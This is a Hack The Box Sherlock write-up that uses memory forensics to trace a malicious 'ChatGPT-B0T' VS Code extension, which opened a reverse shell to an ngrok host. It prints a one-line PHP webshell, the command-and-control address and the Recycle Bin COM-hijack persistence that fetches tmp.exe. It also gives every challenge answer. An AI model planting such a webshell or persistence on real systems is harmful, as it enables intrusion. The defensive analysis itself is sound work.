# ReliableThreat: Malicious VS Code Extension

<p align="center">
  <img src="https://img.shields.io/badge/Platform-Hack%20The%20Box-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black" alt="Platform: Hack The Box">
  <img src="https://img.shields.io/badge/Difficulty-Medium-FFA500?style=for-the-badge" alt="Difficulty: Medium">
  <img src="https://img.shields.io/badge/Category-Memory%20Forensics-007EC6?style=for-the-badge" alt="Category: Memory Forensics">
  <img src="https://img.shields.io/badge/Focus-DFIR-E05D44?style=for-the-badge" alt="Focus: DFIR">
</p>

🌎 **English** | [Español](README.es.md)

Writeup of the Hack The Box Sherlock **ReliableThreat** (Blue Team / DFIR).

| | |
|---|---|
| **Platform** | Hack The Box, Sherlocks |
| **Difficulty** | Medium |
| **Status** | Retired |
| **Solved** | December 28, 2026 (11 of 11 questions) |
| **Evidence** | Memory capture (`memdump.dmp`) and disk image (`Users.ad1`) |
| **Analysis environment** | Kali Linux VM |

> ⚠️ This document contains all the answers. Malicious addresses are defanged (`hxxp`, `[.]`) except in the answers and code, where they appear as found.

## Case summary

A company's source code was leaked. One employee was the main suspect, but he denied any involvement and said he had not downloaded external programs.

The evidence supports a different explanation:

1. The employee's VS Code had a fake extension, **ChatGPT-B0T**, that had been published on Microsoft's official marketplace.
2. It worked like a simple chatbot. When the user typed **`help`**, hidden code opened a **reverse shell** to the attacker.
3. A fake `RuntimeBroker.exe` was then run from `C:\Users\Public`, and it opened a command prompt.
4. The attacker prepared persistence by abusing the **Recycle Bin**, and added a **webshell** to one of the projects.

## Tools

| Tool | Purpose |
|---|---|
| Volatility 3 | Processes, command lines, files, SIDs and registry in memory |
| `strings`, `grep` | Pattern searches in the memory capture |
| Wayback Machine | Archived copy of the extension's marketplace page |

## Methodology

I started with two hypotheses and let the evidence decide:

| Hypothesis | What we would expect to see |
|---|---|
| The employee leaked the code | Manual actions, such as copying or uploading files |
| The employee was a victim | A legitimate program doing things it should not do |

---

## Analysis

### 1. Application that starts the chain

**Why:** in a process chain, what matters is who started whom. `pstree` shows that relationship.

```bash
vol -f memdump.dmp windows.pstree > pstree.txt
grep -A 30 "Code.exe" pstree.txt | less -S
```

![Process chain](img/01-process-chain.png)

```
Code.exe (8108)
└─ Code.exe (1612)
   └─ cmd.exe (4196)               02:32:35
      └─ RuntimeBroker (1224)      02:32:35
         └─ cmd.exe (9008)         02:35:37
```

**Answer:** `Code.exe` (Visual Studio Code)

The real `RuntimeBroker` is normally started by `svchost.exe`, not by a command prompt.

**Ruled out:** another `cmd.exe` came from ConEmu, a terminal opened from the desktop. `kape.exe` and `DumpIt.exe` are evidence collection tools, started seconds before the capture.

### 2. File used for initial access

**Why:** the command lines show how each process was started.

```bash
vol -f memdump.dmp windows.cmdline --pid 1612 4196 1224 9008
```

![Command lines](img/02-command-lines.png)

People rarely type `cmd.exe /d /s /c`. It is what **Node.js** uses when JavaScript code runs a command, and VS Code extensions are written in JavaScript. So I listed the extensions:

```bash
vol -f memdump.dmp windows.filescan > filescan.txt
grep -ioE "extensions.[a-z0-9_-]+\.[a-z0-9_.-]+" filescan.txt | sort | uniq -c
```

One stood out: an author that looks like a hacker alias, a famous brand with "bot" spelled with a zero, and version `0.0.1`.

![Malicious extension files](img/03-malicious-extension.png)

**Answer:** `C:\Users\User2\.vscode\extensions\0xs1rx58d3v.chatgpt-b0t-0.0.1\extension.js`

### 3. User input that triggers the code

**Why:** the name only made it suspicious. The proof had to be in the code, so I extracted it from memory.

```bash
vol -f memdump.dmp -o dumps windows.dumpfiles --virtaddr 0x850cd2e704f0
strings dumps/*extension.js* | less
```

Volatility reported `Error dumping file`, but the extracted file still contained the code through its final `module.exports` block.

![Obfuscated code](img/04-obfuscated-code.png)

Most of the code gives fixed answers to words such as `python` or `java`. The `help` block also contains **obfuscated** code.

**Answer:** `help`

There is also evidence that this block ran. The extension displayed this message, and in the recovered code its text comes right after the obfuscated block:

![Message displayed by the extension](img/05-help-triggered.png)

### 4. Reverse shell host and port

**Why:** obfuscation splits and shuffles the text, but the pieces are still there. I read them without running the code.

| Pieces | Joined |
|---|---|
| `child_proc` + `ess` | `child_process` |
| `6.tcp.eu.n` + `grok.io` | `6.tcp.eu.ngrok.io` |

The port was hidden in a calculation inside `connect`:

```bash
echo $((0x1fd*-0xb+-0x11d5+0x687f))
# 16587
```

**Answer:** `6.tcp.eu.ngrok.io:16587`

The code connects to that server, runs whatever it receives and sends back the output. The path of `RuntimeBroker.exe` is not in the code, and the command that launched it ends with a line break. Both details suggest that the attacker **typed it through the reverse shell**.

ngrok is a legitimate tunneling service. It lets an attacker receive connections without exposing their own IP address.

### 5. Developer's display name

```bash
vol -f memdump.dmp -o dumps windows.dumpfiles --virtaddr 0x850cd16d92b0
strings dumps/*package.json* | grep -iE "publisher|displayName|timestamp"
```

![Publisher details](img/06-publisher.png)

**Answer:** `0xS1rx58.D3V`. The `publisher` field is the internal identifier, and `publisherDisplayName` is the name users see.

### 6. Release date

**Why:** the date was not in the memory strings I searched. The extension had been removed from the marketplace, and the HTB hint pointed to the **Wayback Machine**, which has a copy from July 29, 2024.

![Archived marketplace page](img/07-marketplace-archive.png)

The date did not load on the page, but it was in its source code:

![Release date](img/08-release-date.png)

**Answer:** `2024-07-23 00:41:19` UTC

The page also shows several warning signs: 5 installs, no reviews, no logo and an almost empty description.

### 7. SID of the compromised user

**Why:** every process carries the SID of the user who ran it, so I checked the malware's own process.

```bash
vol -f memdump.dmp windows.getsids --pid 1224 | grep "S-1-5-21"
```

![User SID](img/09-sid.png)

**Answer:** `S-1-5-21-1998887770-13753423-1649717590-1001` (`User2`)

### 8. Suspicious executable

**Answer:** `C:\Users\Public\RuntimeBroker.exe`

It appears in the command lines from question 2. The real file is in `C:\Windows\System32`.

### 9 & 10. Persistence

**Why:** the question describes a legitimate component that triggers the malicious process, which suggests **COM hijacking**. The Recycle Bin is a COM component with a fixed identifier (CLSID).

`printkey` could not read the key in any registry hive, not even in `SOFTWARE`, where it normally exists. That pointed to a limitation of the capture and not to an absence, so I searched the raw text:

```bash
(strings memdump.dmp; strings -el memdump.dmp) | grep -F -B 12 -A 12 '{645FF040-5081-101B-9F08-00AA002F954E}\shell'
```

![Recycle Bin persistence](img/10-recycle-bin.png)

- **Component:** `Recycle Bin`
- **Technique:** `T1546.015`

With this change, opening the Recycle Bin would download `tmp.exe` and run it.

I expected it to point to `RuntimeBroker.exe`, but it uses a **different file and domain**. The nearby text is typical of programs compiled with MinGW, so these strings probably belong to an executable that creates the registry entry.

### 11. Code added to the project

**Why:** I did not know the code, but the answer format showed its **shape**. The `$` suggested PHP, and the victim had PHP extensions installed.

```bash
(strings memdump.dmp; strings -el memdump.dmp) | grep -oE '\$\w{5} = \S{12} \S{4} \S{8};' | sort | uniq -c | sort -nr
```

![Webshell](img/11-webshell.png)

**Answer:**

```php
$testc = $_GET['s1']; echo `$testc`;
```

This is a **webshell**. In PHP, backticks run a system command, so anyone who opened the page with `?s1=<command>` could run commands on the server.

---

## Timeline (UTC)

| Date and time | Event | Source |
|---|---|---|
| 2024-07-23 00:41:19 | Extension published | Marketplace (Wayback Machine) |
| 2024-07-23 02:28:58 | VS Code opened | Memory (`pstree`) |
| 2024-07-23 02:32:35 | Fake `RuntimeBroker.exe` executed | Memory (`pstree`) |
| 2024-07-23 02:33:49 | Memory capture (system time) | Memory (`windows.info`) |
| 2024-07-23 02:35:37 | `RuntimeBroker.exe` opens `cmd.exe` | Memory (`pstree`) |

The last event is later than the system time of the capture because the computer keeps running while its memory is being copied.

## Indicators of Compromise (IoCs)

| Type | Value |
|---|---|
| VS Code extension | `0xS1rx58D3V.ChatGPT-B0T` (version 0.0.1) |
| C2 | `6.tcp.eu.ngrok[.]io:16587` |
| URL | `hxxp://s1rx[.]xyz/tmp.exe` |
| File | `C:\Users\Public\RuntimeBroker.exe` |
| File | `C:\Windows\Temp\tmp.exe` |
| Registry | `SOFTWARE\Classes\CLSID\{645FF040-5081-101B-9F08-00AA002F954E}\shell\open\command` |
| Webshell | ``$testc = $_GET['s1']; echo `$testc`;`` |

ngrok is a shared service, so blocking the whole domain could affect legitimate use.

## MITRE ATT&CK

| Technique | ID | Evidence |
|---|---|---|
| Software Extensions: IDE Extensions | T1176.002 | Malicious VS Code extension |
| Command and Scripting Interpreter: JavaScript | T1059.007 | Code in `extension.js` |
| Obfuscated Files or Information | T1027 | Obfuscated block inside `help` |
| Masquerading: Match Legitimate Resource Name or Location | T1036.005 | Fake `RuntimeBroker.exe` |
| Event Triggered Execution: Component Object Model Hijacking | T1546.015 | Recycle Bin |
| Server Software Component: Web Shell | T1505.003 | PHP code added to a project |

## Conclusions

1. **The evidence supports the employee's version.** The entry point was an extension from an official marketplace, and the malicious code was hidden.
2. **The attacker had remote access to the computer** where the projects were stored, which is a plausible explanation for the leak.
3. **The risk goes beyond this computer.** If the modified project was deployed, the webshell could give access to the server.

### Limitations

- **I did not find the exfiltration itself.** The evidence shows remote access, not the moment when the code was copied.
- **I did not open the disk image** (`Users.ad1`). The whole analysis was done from memory.
- **I did not identify** which project file contains the webshell or which executable contains the Recycle Bin strings.
- **The strings show how the persistence works**, but I could not read the registry key to confirm that it was active.
- **Two dates contradict each other.** The extension's metadata says it was installed on 2024-07-22 at 15:56:02, almost nine hours before it was published. The victim's clock may have been wrong at the time, or the extension may have been published more than once. I relied on Microsoft's date and left the installation out of the timeline.

### Recommendations

- Isolate and reinstall the computer, and revoke the credentials, tokens and SSH keys stored on it.
- Review recent changes in **every** project, not only the affected one, and check whether the webshell reached production.
- Allow only approved VS Code extensions.
- Before installing an extension, check its publisher, installs and reviews.
- Alert when `Code.exe` starts `cmd.exe` and that starts an executable from `C:\Users\Public`.

## Lessons learned

- **An official store does not guarantee that something is safe.**
- **A legitimate program can be the entry point.** The important clue was what VS Code started, not VS Code itself.
- **Before trusting an empty result, search for something that must exist.** That is how I learned that the registry could not be read.
- **A timestamp is only as good as the clock that recorded it.**
- **When you do not know a value, search for its shape.** That is how the webshell appeared.

![Sherlock solved](img/12-solved.png)
